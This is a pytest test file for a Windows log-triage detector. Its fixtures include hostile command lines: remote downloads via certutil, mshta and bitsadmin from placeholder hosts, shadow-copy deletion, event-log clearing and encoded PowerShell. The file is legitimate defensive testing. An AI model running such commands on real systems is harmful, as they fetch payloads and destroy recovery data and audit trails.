from logtriage.normalize import normalize_event
from logtriage.triage import triage


def _events(raw_events):
    return [normalize_event(raw, index) for index, raw in enumerate(raw_events)]


def _by_rule(result):
    grouped = {}
    for finding in result["findings"]:
        grouped.setdefault(finding["rule"], []).append(finding)
    return grouped


def test_powershell_encoded_and_benign() -> None:
    events = _events(
        [
            {
                "EventID": 1,
                "Image": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
                "CommandLine": "powershell.exe -NoP -EncodedCommand SQBFAFgA",
            },
            {
                "EventID": 1,
                "Image": "powershell.exe",
                "CommandLine": "powershell.exe Get-ChildItem C:\\Users",
            },
            {
                "EventID": 1,
                "Image": "C:\\Windows\\System32\\cmd.exe",
                "CommandLine": "cmd.exe -enc",
            },
        ]
    )
    result = triage(events)
    grouped = _by_rule(result)
    findings = grouped["suspicious_powershell"]
    assert len(findings) == 1
    assert findings[0]["event_index"] == 0
    assert findings[0]["severity"] == "high"
    assert "encoded command" in findings[0]["detail"]
    assert "no profile" in findings[0]["detail"]


def test_powershell_medium_only() -> None:
    events = _events(
        [
            {
                "EventID": 1,
                "Image": "pwsh.exe",
                "CommandLine": "powershell.exe -NoProfile -ExecutionPolicy Bypass",
            }
        ]
    )
    finding = _by_rule(triage(events))["suspicious_powershell"][0]
    assert finding["severity"] == "medium"
    assert "no profile" in finding["detail"]
    assert "execution policy bypass" in finding["detail"]


def test_command_lolbins_scheduled_task_and_clear() -> None:
    events = _events(
        [
            {"EventID": 1, "CommandLine": "certutil -urlcache -f http://x/a.exe a.exe"},
            {"EventID": 1, "CommandLine": "mshta https://bad/x.hta"},
            {"EventID": 1, "CommandLine": "schtasks /create /tn x /tr calc.exe /sc once"},
            {"EventID": 1, "CommandLine": "vssadmin delete shadows /all"},
            {"EventID": 1, "CommandLine": "wevtutil cl Security"},
            {"EventID": 1, "CommandLine": "bitsadmin /transfer j http://x/a a"},
        ]
    )
    grouped = _by_rule(triage(events))
    assert len(grouped["lolbin_download"]) == 3
    assert [item["event_index"] for item in grouped["scheduled_task_creation"]] == [2]
    assert [item["event_index"] for item in grouped["event_log_or_shadow_copy_clear"]] == [3, 4]


def test_process_path_and_event_specific_findings() -> None:
    events = _events(
        [
            {
                "EventID": 1,
                "Image": "C:\\Users\\Public\\drop.exe",
                "CommandLine": "drop.exe",
            },
            {
                "EventID": 1,
                "Image": "/tmp/evil.sh",
                "CommandLine": "evil.sh",
            },
            {
                "EventID": 1,
                "Image": "C:\\Users\\Public\\notes.txt",
                "CommandLine": "notepad notes.txt",
            },
            {
                "EventID": 10,
                "SourceImage": "C:\\Temp\\x.exe",
                "TargetImage": "C:\\Windows\\System32\\lsass.exe",
                "GrantedAccess": "0x1010",
            },
            {
                "EventID": 8,
                "SourceImage": "C:\\Temp\\a.exe",
                "TargetImage": "C:\\Windows\\System32\\svchost.exe",
            },
            {
                "EventID": 13,
                "TargetObject": "HKLM\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\\Updater",
            },
            {
                "EventID": 7045,
                "ServiceName": "EvilSvc",
                "ImagePath": "C:\\Temp\\svc.exe",
            },
        ]
    )
    grouped = _by_rule(triage(events))
    assert [item["event_index"] for item in grouped["suspicious_process_path"]] == [0, 1]
    lsass = grouped["lsass_access"][0]
    assert lsass["event_id"] == 10
    assert "GrantedAccess=0x1010" in lsass["detail"]
    assert grouped["process_injection"][0]["severity"] == "high"
    assert grouped["run_key_persistence"][0]["event_index"] == 5
    service = grouped["service_creation"][0]
    assert service["event_id"] == 7045
    assert "EvilSvc" in service["detail"]


def test_failed_logons_and_success_after_failures() -> None:
    raw = [
        {
            "EventID": 4625,
            "TimeCreated": f"2026-12-15T21:00:0{i}Z",
            "IpAddress": "203.0.113.5",
            "TargetUserName": "admin",
            "Computer": "DC1",
        }
        for i in range(1, 6)
    ]
    raw.extend(
        [
            {
                "EventID": 4625,
                "IpAddress": "203.0.113.6",
                "TargetUserName": "bob",
            },
            {
                "EventID": 4624,
                "IpAddress": "203.0.113.5",
                "TargetUserName": "admin",
                "Computer": "DC1",
                "TimeCreated": "2026-12-15T21:01:00Z",
            },
        ]
    )
    result = triage(_events(raw))
    grouped = _by_rule(result)
    multiple = grouped["multiple_failed_logons"]
    assert len(multiple) == 1
    assert multiple[0]["event_index"] == 0
    assert "5 failed logons from 203.0.113.5" in multiple[0]["detail"]
    success = grouped["success_after_failures"]
    assert len(success) == 1
    assert success[0]["event_index"] == 6
    assert success[0]["host"] == "DC1"
    assert "after 5 failed logons" in success[0]["detail"]
    assert result["summary"]["by_severity"]["high"] == 2


def test_thresholds_not_triggered_and_empty() -> None:
    raw = [{"EventID": 4625, "IpAddress": "203.0.113.9"} for _ in range(4)]
    assert triage(_events(raw))["findings"] == []
    below_success_threshold = [
        {"EventID": 4625, "IpAddress": "203.0.113.9"},
        {"EventID": 4625, "IpAddress": "203.0.113.9"},
        {"EventID": 4624, "IpAddress": "203.0.113.9"},
    ]
    assert triage(_events(below_success_threshold))["findings"] == []
    empty = triage([])
    assert empty["findings"] == []
    assert empty["summary"] == {
        "events": 0,
        "findings": 0,
        "by_severity": {"high": 0, "medium": 0, "low": 0},
        "by_rule": {},
    }
